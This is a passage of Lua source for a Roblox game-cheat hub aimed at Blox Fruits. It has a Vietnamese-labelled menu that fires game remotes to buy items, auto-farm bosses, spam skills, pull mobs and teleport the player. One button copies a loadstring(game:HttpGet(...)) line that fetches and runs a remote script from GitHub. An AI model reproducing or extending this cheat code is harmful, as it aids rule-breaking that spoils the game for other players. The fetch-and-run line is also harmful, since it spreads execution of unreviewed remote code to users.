			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Pipe")
		end,
	})
	Players:AddButton({
		Name = "Dual-Headed Blade [ 400,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Dual-Headed Blade")
		end,
	})
	Players:AddButton({
		Name = "Bisento [ 1,200,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Bisento")
		end,
	})
	Players:AddButton({
		Name = "Soul Cane [ 750,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Soul Cane")
		end,
	})
	Players:AddButton({
		Name = "Pole v.2 [ 5,000 Fragments ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("ThunderGodTalk")
		end,
	})
	Players:AddSection("Gun")
	Players:AddButton({
		Name = "Slingshot [ 5,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Slingshot")
		end,
	})
	Players:AddButton({
		Name = "Musket [ 8,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Musket")
		end,
	})
	Players:AddButton({
		Name = "Flintlock [ 10,500 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Flintlock")
		end,
	})
	Players:AddButton({
		Name = "Refined Slingshot [ 30,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Refined Flintlock")
		end,
	})
	Players:AddButton({
		Name = "Dual Flintlock [ 65,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Dual Flintlock")
		end,
	})
	Players:AddButton({
		Name = "Cannon [ 100,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyItem", "Cannon")
		end,
	})
	Players:AddButton({
		Name = "Kabucha [ 1,500 Fragments ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local commF_ = ReplicatedStorage.Remotes.CommF_
			commF_:InvokeServer("BlackbeardReward", "Slingshot", "1")
			commF_:InvokeServer("BlackbeardReward", "Slingshot", "2")
		end,
	})
	Players:AddButton({
		Name = "Bizarre Rifle [ 250 Ectoplasm ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local commF_ = ReplicatedStorage.Remotes.CommF_
			local v37 = { "Ectoplasm", "Buy", 1 }
			commF_:InvokeServer(unpack(v37))
			commF_:InvokeServer(unpack(v37))
		end,
	})
	Players:AddSection("Abilities Shop")
	Players:AddButton({
		Name = "Skyjump [ 10,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyHaki", "Geppo")
		end,
	})
	Players:AddButton({
		Name = "Buso Haki [ 25,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyHaki", "Buso")
		end,
	})
	Players:AddButton({
		Name = "Observation Haki [ 750,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("KenTalk", "Buy")
		end,
	})
	Players:AddButton({
		Name = "Soru [ 100,000 Beli ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer("BuyHaki", "Soru")
		end,
	})
	Players:AddSection("Misc Shop")
	Players:AddButton({
		Name = "Buy Refund Stat [ 2,500 Fragments ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local commF_ = ReplicatedStorage.Remotes.CommF_
			commF_:InvokeServer("BlackbeardReward", "Refund", "1")
			commF_:InvokeServer("BlackbeardReward", "Refund", "2")
		end,
	})
	Players:AddButton({
		Name = "Buy Reroll Race [ 3,000 Fragments ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local commF_ = ReplicatedStorage.Remotes.CommF_
			commF_:InvokeServer("BlackbeardReward", "Reroll", "1")
			commF_:InvokeServer("BlackbeardReward", "Reroll", "2")
		end,
	})
	Players:AddButton({
		Name = "Buy Ghoul Race",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer(unpack({
				[1] = "Ectoplasm",
				[2] = "Change",
				[3] = 4,
			}))
		end,
	})
	Players:AddButton({
		Name = "Buy Cyborg Race [ 2,500 Fragments ]",
		Callback = function()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			ReplicatedStorage.Remotes.CommF_:InvokeServer(unpack({
				[1] = "CyborgTrainer",
				[2] = "Buy",
			}))
		end,
	})
	Players:AddToggle({
		FarmFlags = { "BuyDrago" },
		Name = "Buy Drago Race",
		Description = "Đổi tộc Tày (Rồng)",
		Default = false,
		Flag = "SwapDragoRace",
		Callback = function(buyDrago)
			_G.BuyDrago = buyDrago
		end,
	})
	Players = v32:MakeTab({ Title = "Farm", Icon = "home" })
	v2 = v32:MakeTab({ Title = "Hop Farm" })
	v32.SecretQuestTab = v32:MakeTab({ Title = "Auto Level 3000", Icon = "scroll" })
	local callback3 = v32:MakeTab({ Title = "Quest And Item", Icon = "swords" })
	local v179 = v32:MakeTab({ Title = "Combat Settings", Icon = "swords" })
	Players:AddSection("Weapon & Position")
	Players:AddDropdown({
		Name = "Choose Weapon",
		Description = "Chọn công cụ bạn muốn sử dụng",
		Options = { "Melee", "Blox Fruit", "Sword", "Gun" },
		Default = "Melee",
		Flag = "weapon_choice",
		Callback = function(chooseWP)
			_G.ChooseWP = chooseWP
		end,
	})
	Players:AddSlider({
		Title = "Độ cao Farm (Melee/Sword)",
		Min = 10,
		Max = 100,
		Default = 30,
		Flag = "farm_height_2",
		Callback = function(farmHeight)
			_G.FarmHeight = farmHeight
		end,
	})
	v179:AddSection("Weapon & Position")
	v179:AddToggle({
		Name = "Auto Turn on Spin Position",
		Description = "Khá bảnh quay tròn",
		Default = false,
		Flag = "RandomAround",
		Callback = function(p)
			RandomCFrame = p
		end,
	})
	v179:AddSection("Global Skill Spam")
	v3 = _G
	v3.SelectedGlobalSkillWeapons = v3.SelectedGlobalSkillWeapons or {
		"Melee",
		"Sword",
		"Blox Fruit",
		"Gun",
	}
	v3 = _G
	v3.SelectedGlobalSkills = v3.SelectedGlobalSkills or { "Z", "X", "C" }
	v3 = _G
	v3.GlobalSkillDelay = v3.GlobalSkillDelay or 0.1
	local options = { "Z", "X", "C", "V", "F" }
	local v181 = {}
	v181.Melee = { Z = true, X = true, C = true }
	v181.Sword = { Z = true, X = true }
	v181["Blox Fruit"] = {
		Z = true,
		X = true,
		C = true,
		V = true,
		F = true,
	}
	v181.Gun = { Z = true, X = true }

	local function v182(p)
		if not p then
			local selectedGlobalSkillWeapons = #(_G.SelectedGlobalSkillWeapons or {}) > 0
				and _G.SelectedGlobalSkillWeapons

			if not selectedGlobalSkillWeapons then
				return { "Melee" }
			end

			return selectedGlobalSkillWeapons
		end

		return { p }
	end

	local function v183(key)
		local v39 = v181[key] or {}
		local set = {}
		local result = {}

		for _, v40 in ipairs(_G.SelectedGlobalSkills or {}) do
			set[v40] = true
		end

		local v40 = next(set) == nil

		for _, v41 in ipairs(options) do
			if not v39[v41] then
				continue
			end

			if v40 then
				result[#result + 1] = v41
			elseif set[v41] then
				result[#result + 1] = v41
			end
		end

		return result
	end

	function UseGlobalSkills(p, callback)
		for _, v39 in ipairs(v182(p)) do
			if callback and not callback() then
				return
			end

			pcall(function()
				weaponSc(v39)
			end)
			task.wait(0.1)

			for _, v40 in ipairs(v183(v39)) do
				if callback and not callback() then
					return
				end

				Useskills(v39, v40)
				task.wait(_G.GlobalSkillDelay or 0.1)
			end

			task.wait(0.5)
		end
	end

	v179:AddDropdown({
		Name = "Choose Skill Weapon",
		Options = { "Melee", "Sword", "Blox Fruit", "Gun" },
		MultiSelect = true,
		Default = { "Melee", "Sword", "Blox Fruit", "Gun" },
		Flag = "global_skill_weapons",
		Callback = function(items)
			_G.SelectedGlobalSkillWeapons = {}

			if type(items) ~= "table" then
				return
			end

			for k, item in pairs(items) do
				local selectedGlobalSkillWeapons, v39

				if item == true and type(k) == "string" then
					selectedGlobalSkillWeapons = _G.SelectedGlobalSkillWeapons
					v39 = #_G.SelectedGlobalSkillWeapons + 1
					item = k
				else
					if type(k) ~= "number" or type(item) ~= "string" then
						continue
					end

					selectedGlobalSkillWeapons = _G.SelectedGlobalSkillWeapons
					v39 = #_G.SelectedGlobalSkillWeapons + 1
				end

				selectedGlobalSkillWeapons[v39] = item
			end
		end,
	})
	v179:AddDropdown({
		Name = "Choose Skills",
		Options = options,
		MultiSelect = true,
		Default = { "Z", "X", "C" },
		Flag = "global_skill_keys",
		Callback = function(items)
			_G.SelectedGlobalSkills = {}

			if type(items) ~= "table" then
				return
			end

			for k, item in pairs(items) do
				if item == true and type(k) == "string" then
					_G.SelectedGlobalSkills[#_G.SelectedGlobalSkills + 1] = k
				elseif type(k) == "number" and type(item) == "string" then
					_G.SelectedGlobalSkills[#_G.SelectedGlobalSkills + 1] = item
				end
			end
		end,
	})
	v179:AddSlider({
		Name = "Skill Delay (ms)",
		Min = 50,
		Max = 1000,
		Default = 100,
		Flag = "global_skill_delay",
		Callback = function(p)
			_G.GlobalSkillDelay = p / 1000
		end,
	})
	v3 = _G
	v3.GlobalSkillHold = v3.GlobalSkillHold or {}

	for _, v39 in ipairs(options) do
		v179:AddSlider({
			Name = "Hold Skill " .. v39 .. " (ms)",
			Min = 10,
			Max = 2000,
			Default = 10,
			Flag = "global_skill_hold_" .. string.lower(v39),
			Callback = function(p)
				local globalSkillHold = _G.GlobalSkillHold
				local v40 = p / 1000
				globalSkillHold[v39] = v40
			end,
		})
	end

	v179:AddSection("Attack")
	v179:AddToggle({
		Name = "Fast Attack",
		Description = "Đánh Nhanh",
		Default = true,
		Flag = "Initialize",
		Callback = function(seriality)
			_G.Seriality = seriality
		end,
	})
	v179:AddToggle({
		Name = "Fast Attack Players",
		Description = "Bật/tắt fastattack lên người chơi",
		Default = true,
		Flag = "FastAttackPlayers",
		Callback = function(fastAttackPlayers)
			_G.FastAttackPlayers = fastAttackPlayers
		end,
	})
	v179:AddToggle({
		Name = "Double Attack With M1 Fruits",
		Description = "Đánh bằng M1 trái ác quỷ không cần trang bị",
		Default = false,
		Flag = "MagicFruits",
		Callback = function(magicFastFruit)
			_G.MagicFastFruit = magicFastFruit
		end,
	})
	v179:AddToggle({
		Name = "Auto Shoot Gun (Risk)",
		Description = "Tự Động Bắn Súng",
		Default = true,
		Flag = "autoshootgun",
		Callback = function(shoot)
			_G.Shoot = shoot
		end,
	})
	v179:AddSection("Bring Mobs")
	v179:AddDropdown({
		Name = "Bring Mob Max",
		Description = "Số Lượng Gom Quái",
		Flag = "BringMobMax",
		Default = "6",
		Options = { "2", "3", "4", "5", "6", "10" },
		Callback = function(p)
			_G.MobM = tonumber(p)
		end,
	})
	v179:AddDropdown({
		Name = "Bring Mob Mode",
		Description = "Khoảng Cách Bring",
		Flag = "BringMode",
		Default = "400",
		Options = { "250", "300", "350", "400", "450", "500" },
		Callback = function(p)
			_G.BringRange = tonumber(p)
		end,
	})
	v179:AddToggle({
		Name = "Bring Mobs",
		Description = "Gom quái",
		Default = true,
		Flag = "Bringmob",
		Callback = function(p)
			_B = p

			if not p then
				BringEnemy()
			end
		end,
	})
	v179:AddSection("Auto Abilities")
	v179:AddToggle({
		Name = "Auto Turn on Buso",
		Description = "Bật Haki Tay",
		Default = true,
		Flag = "BusuAura",
		Callback = function(p)
			Boud = p
		end,
	})
	v179:AddToggle({
		Name = "Auto Turn on Ken",
		Description = "Bật Haki Quan Sát",
		Default = false,
		Flag = "KenAura2",
		Callback = function(autoKen)
			_G.AutoKen = autoKen
		end,
	})
	v179:AddToggle({
		Name = "Auto Turn on Race V3",
		Description = "Bật tộc V3",
		Default = false,
		Flag = "RaceV3Aura",
		Callback = function(raceClickAutov)
			_G.RaceClickAutov3 = raceClickAutov
		end,
	})
	v179:AddToggle({
		Name = "Auto Turn on Race V4",
		Description = "Bật tộc V36",
		Default = false,
		Flag = "RaceV4Aura",
		Callback = function(raceClickAutov)
			_G.RaceClickAutov4 = raceClickAutov
		end,
	})
	v2:AddSection("Hop Farm")
	v2:AddParagraph({
		Title = "Crash, use new hop",
		Content = "Bấm vào đây để copy script hop mới.",
		Callback = function()
			setclipboard("loadstring(game:HttpGet(\"https://raw.githubusercontent.com/realkidhub/realkid/refs/heads/main/RealKidHop.lua\"))()")
		end,
	})
	v2:AddButton({
		Name = "Open Menu Hop Farm",
		Description = "Mở Menu Hop Farm",
		Callback = function()
			task.spawn(thread)
		end,
	})
	v2:AddToggle({
		Name = "Auto Open Menu Hop Farm",
		Description = "Tự động mở Menu Hop Farm khi vào game",
		Default = false,
		Flag = "AutoOpenMenuHopFarm",
		Callback = function(p)
			if not p then
				return
			end

			task.spawn(thread)
		end,
	})
	task.spawn(function()
		while task.wait(Sec) do
			pcall(function()
				if not _G.ChooseWP then
					return
				end

				for _, child in ipairs(plr.Backpack:GetChildren()) do
					if child.ToolTip == _G.ChooseWP then
						_G.SelectWeapon = child.Name
						break
					end
				end
			end)
		end
	end)
	v32.SecretQuestTab:AddSection("Secret Quest Sea 1")
	local v184 = v32.SecretQuestTab:AddParagraph("Secret Quest Status", "Đang tải tiến độ...")
	v32.SecretQuestTab.CurrentStatus = v32.SecretQuestTab:AddParagraph("Current Quest", "Auto Secret Quest đang tắt.")
	v32.SecretQuestTab.HintStatus = v32.SecretQuestTab:AddParagraph(
		"Upcoming Secret Quest",
		"Bật Auto Secret Quest để kiểm tra hint server."
	)
	v32.SecretQuestTab:AddToggle({
		FarmFlags = { "AutoHiddenQuest" },
		Name = "Auto Secret Quest",
		Description = "Hỗ trợ làm nhiệm vụ bí mật 39/39 quest",
		Default = false,
		Flag = "AutoHiddenQuest",
		Callback = function(autoHiddenQuest)
			if getgenv().Flags.AutoHiddenQuest ~= autoHiddenQuest then
				return
			end

			_G.AutoHiddenQuest = autoHiddenQuest
			local currentStatus = v32.SecretQuestTab.CurrentStatus
			local setDesc = currentStatus.SetDesc

			if autoHiddenQuest then
				setDesc(currentStatus, "Đang kiểm tra quest...")
			else
				setDesc(currentStatus, "Auto Secret Quest đang tắt.")
			end
		end,
	})
	v32.SecretQuestTab:AddToggle({
		Name = "Auto Hop Secret Hint",
		Description = "Chỉ tìm quest hint chưa xong mỗi giờ khi có. Cần bật Auto Secret Quest.",
		Default = false,
		Flag = "AutoHopSecretHint",
		Callback = function(autoHopSecretHint)
			_G.AutoHopSecretHint = autoHopSecretHint
		end,
	})

	if Dungeons then
		Players:AddSection("Farm")

		local function v185(p)
			return getgenv().RealKidInventoryModules.Config.match(p.ItemId):unwrap().Quality
		end

		local function v186()
			local v40
			local v41 = -1e999
			local v42 = math.floor(math.clamp(tonumber(getgenv().Flags.SwordMasteryTarget) or 600, 1, 600))

			for _, v43 in pairs(GetInventoryByType("Sword")) do
				if not (type(v43) == "table" and v43.Name and (tonumber(v43.Mastery) or 0) < v42) then
					continue
				end

				local quality = v185(v43)
				local rarityValue = tonumber(quality and quality.RarityValue) or -1

				if not (not v40 or v41 < rarityValue or rarityValue == v41 and v43.Name < v40.Name) then
					continue
				end

				v41 = rarityValue
				v40 = v43
			end

			if not v40 then
				return
			end

			if not GetBP(v40.Name) then
				replicated.Remotes.CommF_:InvokeServer("LoadItem", v40.Name)
			end

			return v40.Name
		end

		local function v187(instance, p, p2)
			local humanoidRootPart = instance and instance:FindFirstChild("HumanoidRootPart")

			if humanoidRootPart and (_G.FarmMastery_Dev or _G.FarmMastery_G) then
				local getgenv = getgenv()
				getgenv.Mousepos = CFrame.new(humanoidRootPart.Position)
			end

			if _G.FarmMastery_Dev then
				v6.Mas(instance, p)
				return
			end

			if _G.FarmMastery_G then
				v6.Masgun(instance, p)
				return
			end

			if not _G.FarmMastery_S then
				v6.Kill(instance, p, p2)
				return
			end

			local v40 = v186()

			if v40 then
				v6.Sword(instance, p, v40)
			else
				v6.Kill(instance, p, p2)
			end
		end

		local v188 = Players:AddParagraph("Cake Prince", "Killed: Đang tải...")
		task.spawn(function()
			while task.wait(0.5) do
				pcall(function()
					local ReplicatedStorage = game:GetService("ReplicatedStorage")
					local v41 = ReplicatedStorage.Remotes.CommF_:InvokeServer("CakePrinceSpawner", true)
					local v42 = string.match(tostring(v41 or ""), "%d+")

					if v42 then
						v188:SetDesc("Còn lại: " .. 500 - tonumber(v42) .. " / 500")
					else
						v188:SetDesc("Đã Spawn Boss !")
					end
				end)
			end
		end)
		local v189 = Players:AddParagraph("Bones", "Bones: Đang tải...")
		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					v189:SetDesc("Bones: " .. GetM("Bones"))
				end)
			end
		end)
		Players:AddDropdown({
			Name = "Choose Farm Target",
			Description = "Chọn mục tiêu farm",
			Options = { "Auto Level", "Cake Prince", "Bones" },
			Default = "Auto Level",
			Flag = "selected_farm_target",
			Callback = function(selectedFarmTarget)
				_G.SelectedFarmTarget = selectedFarmTarget
			end,
		})
		Players:AddToggle({
			FarmFlags = { "Level", "Auto_Cake_Prince", "AutoFarm_Bone" },
			Name = "Auto Farm",
			Description = "Tự động farm mục tiêu đã chọn",
			Default = false,
			Flag = "auto_farm_general",
			Callback = function(autoFarmGeneral)
				_G.AutoFarmGeneral = autoFarmGeneral
				local selected_farm_target = getgenv().Flags.selected_farm_target or _G.SelectedFarmTarget

				if autoFarmGeneral then
					_G.Level = selected_farm_target == "Auto Level"
					_G.Auto_Cake_Prince = selected_farm_target == "Cake Prince"
					_G.AutoFarm_Bone = selected_farm_target == "Bones"
				else
					_G.Level = false
					_G.Auto_Cake_Prince = false
					_G.AutoFarm_Bone = false
				end
			end,
		})
		Players:AddToggle({
			Name = "Ignore Cake Prince",
			Description = "Bỏ qua Cake Prince khi farm",
			Default = false,
			Flag = "ignore_cake_prince",
			Callback = function(ignoreCakePrince)
				_G.IgnoreCakePrince = ignoreCakePrince
			end,
		})

		local function v190(instance): boolean
			if not instance then
				return false
			end

			if not instance.Parent then
				return false
			end

			if instance.Name ~= "Cake Prince" and instance.Name ~= "Dough King" then
				return true
			end

			if not v11 then
				local character = plr.Character
				local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
				local humanoid = character and character:FindFirstChildOfClass("Humanoid")
				local humanoidRootPart2 = instance:FindFirstChild("HumanoidRootPart")

				if not humanoidRootPart then
					return false
				end

				if not humanoid then
					return false
				end

				if not (humanoid.Health <= 0) and humanoidRootPart2 then
					if not ((humanoidRootPart.Position - humanoidRootPart2.Position).Magnitude < 1000) then
						local cakeLoaf = workspace.Map:FindFirstChild("CakeLoaf")
						local bigMirror = cakeLoaf and cakeLoaf:FindFirstChild("BigMirror")
						local bigMirrorMain = bigMirror and bigMirror:FindFirstChild("Main")

						if not bigMirrorMain then
							_tp(CFrame.new(-2124, 69, -12401))
							return false
						end

						if v18 then
							v18:Cancel()
							v18 = nil
						end

						v148()
						firetouchinterest(humanoidRootPart, bigMirrorMain, 0)
						task.wait(0.1)
						firetouchinterest(humanoidRootPart, bigMirrorMain, 1)
						return false
					end

					return true
				end
			end

			return false
		end

		task.spawn(function()
			local commF_ = replicated:WaitForChild("Remotes"):WaitForChild("CommF_")
			local enemies = workspace:WaitForChild("Enemies")
			workspace:WaitForChild("Map")
			local cframe = CFrame.new(-2091.911865234375, 70.00884246826172, -12142.8359375)
			local cframe2 = CFrame.new(-1927.92, 37.8, -12842.54)
			local cframe3 = CFrame.new(-9516.99, 172.01, 6078.46, 0, 0, -1, 0, 1, 0, 1, 0, 0)
			local cframe4 = CFrame.new(-5417.66, 312.41, -2822.91)
			local v42 = { "Reborn Skeleton", "Living Zombie", "Demonic Soul", "Posessed Mummy" }
			local v43 = { "Cookie Crafter", "Cake Guard", "Baking Staff", "Head Baker" }
			local v44 = { "Diablo", "Urban", "Deandre", "Tyrant of the Skies" }
			local set = {}

			for _, v45 in ipairs(v42) do
				set[v45] = true
			end

			local cframe5 = CFrame.new(-5077.81, 314.8, -2982.93)
			Vector3.new(-5077.81005859375, 314.79998779296875, -2982.929931640625)
			local vector3 = Vector3.new(-5077.81005859375, 314.79998779296875, -2982.929931640625)
			local v45 = {
				{ "StartQuest", "CakeQuest2", 2 },
				{ "StartQuest", "CakeQuest2", 1 },
				{ "StartQuest", "CakeQuest1", 1 },
				{ "StartQuest", "CakeQuest1", 2 },
			}

			local function fn()
				local selected = _G.TravelDres and World1 and plr.Data.Level.Value >= 700

				if not selected then
					local autoZou = _G.AutoZou

					if not autoZou then
						return autoZou
					end

					local world2 = World2

					if not world2 then
						return world2
					end

					return plr.Data.Level.Value >= 1500
				end

				return selected
			end

			local v46 = {
				{ "StartQuest", "HauntedQuest2", 2 },
				{ "StartQuest", "HauntedQuest2", 1 },
				{ "StartQuest", "HauntedQuest1", 1 },
				{ "StartQuest", "HauntedQuest1", 2 },
			}

			while task.wait(Sec) do
				if not (_G.AutoMiror or _G.AutoRipIngay or _G.AutoRaidCastle or _G.TweenFruit or _G.AutoFactory or _G.FarmEliteHunt or _G.FarmTyrant or _G.Level or _G.Auto_Cake_Prince or _G.AutoFarm_Bone or _G.Dojo_WhiteBelt_Farm or _G.AutoStackDarkbeard) then
					continue
				end

				pcall(function()
					local character = plr.Character
					local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

					if not humanoidRootPart then
						return
					end

					local v47, v48 = v12()

					if v47 then
						string.lower(v48)
					end

					local v49 = _G.AutoMiror and World3 and GetConnectionEnemies("Dough King")

					if v49 then
						while true do
							task.wait()

							if v49:FindFirstChild("HumanoidRootPart") and v190(v49) then
								v6.Kill(v49, _G.AutoMiror)
								BringEnemy()
							end

							if _G.AutoMiror then
								if not v49.Parent then
									return
								end

								if v49.Humanoid.Health <= 0 then
									return
								end
							else
								return
							end
						end
					else
						local v50 = _G.AutoStackDarkbeard and World2 and GetConnectionEnemies("Darkbeard")

						if v50 then
							while true do
								task.wait()
								v6.Kill(v50, _G.AutoStackDarkbeard)

								if not _G.AutoStackDarkbeard then
									break
								end

								if not v50.Parent then
									return
								end

								if v50.Humanoid.Health <= 0 then
									return
								end
							end
						else
							if _G.AutoRipIngay and World3 and GetConnectionEnemies("rip_indra True Form") then
								_tp(CFrame.new(-5077.81, 314.8, -2982.93))
								local rip_indraTrueForm = enemies:FindFirstChild("rip_indra True Form")
									or enemies:FindFirstChild("rip_indra")

								if
									rip_indraTrueForm
									and rip_indraTrueForm:FindFirstChild("Humanoid")
									and rip_indraTrueForm.Humanoid.Health > 0
								then
									if v47 then
										commF_:InvokeServer("AbandonQuest")
										task.wait(0.5)
									end

									repeat
										task.wait()
										v6.Kill(rip_indraTrueForm, _G.AutoRipIngay)
										BringEnemy()
									until
										not (_G.AutoRipIngay and rip_indraTrueForm.Parent and rip_indraTrueForm:FindFirstChild("Humanoid"))
										or rip_indraTrueForm.Humanoid.Health <= 0

									task.wait(2)
									return
								end
							end

							if _G.AutoRaidCastle and World3 then
								local v51 = v117()

								if v51 then
									if (humanoidRootPart.Position - vector3).Magnitude > 1000 then
										_tp(cframe5)
										task.wait(0.5)
									end

									repeat
										task.wait()

										if v51.Parent ~= enemies then
											break
										end

										v6.Kill(v51, _G.AutoRaidCastle)
										BringEnemy()
									until
										not _G.AutoRaidCastle
										or v51.Parent ~= enemies
										or not (v51:FindFirstChild("HumanoidRootPart") and v51:FindFirstChild("Humanoid"))
										or v51.Humanoid.Health <= 0

									task.wait(0.5)
									return
								elseif v117(true) then
									_tp(cframe5)
									task.wait(0.5)
									return
								end
							end

							if _G.TweenFruit then
								for _, child in ipairs(workspace:GetChildren()) do
									if not ((child:IsA("Tool") or child:IsA("Model")) and (child.Name:sub(-6) == " Fruit" or child.Name == "Fruit ")) then
										continue
									end

									local handle = child:FindFirstChild("Handle")
										or child:FindFirstChildWhichIsA("BasePart")

									if handle then
										_tp(handle.CFrame)
										return
									end
								end
							end

							if _G.AutoFactory then
								local v51 = GetConnectionEnemies("Core")

								if v51 and v51:FindFirstChild("Humanoid") and v51.Humanoid.Health > 0 then
									_tp(CFrame.new(448.46756, 204.356781, -441.389252))

									while true do
										task.wait()
										v6.Kill(v51, _G.AutoFactory)

										if not _G.AutoFactory then
											break
										end

										if not v51.Parent then
											return
										end

										if v51.Humanoid.Health <= 0 then
											return
										end
									end

									return
								end
							end

							local v51 = _G.FarmEliteHunt
								and World3
								and GetConnectionEnemies(v9 and v9.Info and v9.Info.Elite or v44)

							if v51 then
								if v47 then
									if v10(v51.Name, true) then
										if v51.Parent == enemies then
											repeat
												task.wait(0.1)
												v6.Kill(v51, _G.FarmEliteHunt)
												BringEnemy()
											until
												not (_G.FarmEliteHunt and v51.Parent)
												or v51.Humanoid.Health <= 0
												or not v10(v51.Name, true)

											task.wait(1.5)
										else
											if not v51:FindFirstChild("HumanoidRootPart") then
												return
											end

											_tp(v51.HumanoidRootPart.CFrame)
										end

										return
									end
								else
									local eliteHunter = workspace.NPCs:FindFirstChild("Elite Hunter")

									if eliteHunter and eliteHunter:FindFirstChild("HumanoidRootPart") then
										_tp(eliteHunter.HumanoidRootPart.CFrame * CFrame.new(0, 0, 10))
									else
										local _tp = _tp
										_tp(cframe4 * CFrame.new(0, 0, 10))
									end

									task.wait(0.5)
									commF_:InvokeServer("EliteHunter")
									task.wait(0.5)
									return
								end
							elseif _G.FarmTyrant and World3 then
								if _G.IsBreakingBottles then
									return
								end

								local v52 = GetConnectionEnemies("Tyrant of the Skies")
								local v53

								if v52 then
									v53 = v52
								elseif _G.AcceptQuestC and not v47 then
									local cframe6 = CFrame.new(-16666.57, 105.29, 1576.69)

									if (cframe6.Position - humanoidRootPart.Position).Magnitude > 8 then
										_tp(cframe6)
									else
										task.wait(0.5)
										commF_:InvokeServer("StartQuest", "TikiQuest3", math.random(1, 2))
										task.wait(0.5)
									end

									return
								else
									v53 = GetConnectionEnemies({
										"Serpent Hunter",
										"Skull Slayer",
										"Isle Champion",
										"Sun-kissed Warrior",
									})
								end

								if v53 and v53:FindFirstChild("HumanoidRootPart") and v6.Alive(v53) then
									v187(v53, _G.FarmTyrant)

									if not v52 then
										BringEnemy()
									end

									return
								else
									local vector3_2 = Vector3.new(-8329363 / 512, 152.61599731445312, 1390.77294921875)

									if not ((humanoidRootPart.Position - vector3_2).Magnitude > 5) then
										return
									end

									_tp(CFrame.new((Vector3.new(-8329363 / 512, 152.61599731445312, 1390.77294921875))))
									return
								end
							elseif _G.Auto_Cake_Prince and World3 then
								local v52 = GetConnectionEnemies(_G.IgnoreCakePrince and { "Dough King" } or {
									"Cake Prince",
									"Dough King",
								})

								if v52 then
									if not v190(v52) then
										return
									end

									repeat
										task.wait()

										if not v190(v52) then
											return
										end

										if CheckCakePrinceSkill() then
											_tp(v52.HumanoidRootPart.CFrame * CFrame.new(0, 100, 0))
											task.wait(0.6)
										else
											v187(v52, _G.Auto_Cake_Prince)
										end
									until
										not (_G.Auto_Cake_Prince and v52.Parent and v52:FindFirstChild("Humanoid"))
										or v52.Humanoid.Health <= 0

									task.wait(0.5)
									return
								end

								commF_:InvokeServer("CakePrinceSpawner")

								if _G.AcceptQuestC and not v47 then
									if (humanoidRootPart.Position - cframe2.Position).Magnitude > 8 then
										_tp(cframe2)
										return
									else
										task.wait(0.5)
										local unpack = unpack
										commF_:InvokeServer(unpack(v45[math.random(1, 4)]))
										task.wait(0.8)
										return
									end
								else
									local v53 = GetConnectionEnemies(v43, true)

									if v53 then
										while true do
											task.wait()

											if v53.Parent ~= enemies then
												break
											end

											v187(v53, _G.Auto_Cake_Prince)
											BringEnemy()

											if not _G.Auto_Cake_Prince then
												return
											end

											if v53.Parent ~= enemies then
												return
											end

											if not v53:FindFirstChild("HumanoidRootPart") then
												return
											end

											if not v53:FindFirstChild("Humanoid") then
												return
											end

											if v53.Humanoid.Health <= 0 then
												return
											end
										end
									else
										_tp(cframe)
									end

									return
								end
							elseif _G.Level or _G.Dojo_WhiteBelt_Farm then
								if _G.Level and fn() then
									return
								end

								local v52 = QuestNeta()

								if not v52 then
									task.wait(0.5)
									return
								end

								if not v52[1] then
									task.wait(0.5)
									return
								end

								local v53 = v52[1]
								local v54 = v52[2]
								local v55 = v52[3]
								local v56 = v52[4]
								local v57 = v52[5]
								local v58 = string.lower(v53)

								if v47 then
									if v13(v53, v55) then
										local v59

										for _, child in pairs(enemies:GetChildren()) do
											local humanoid = child:FindFirstChildOfClass("Humanoid")

											if
												humanoid
												and humanoid.Health > 0
												and child:FindFirstChild("HumanoidRootPart")
												and (child.Name == v53 or string.find(string.lower(child.Name), v58, 1))
												and (v53 ~= "Prisoner" or not child:FindFirstChild("Clothing"))
											then
												v59 = child
												break
											end
										end

										if v59 then
											while true do
												task.wait(0.1)

												if _G.Level and fn() then
													break
												end

												if not v59.Parent then
													return
												end

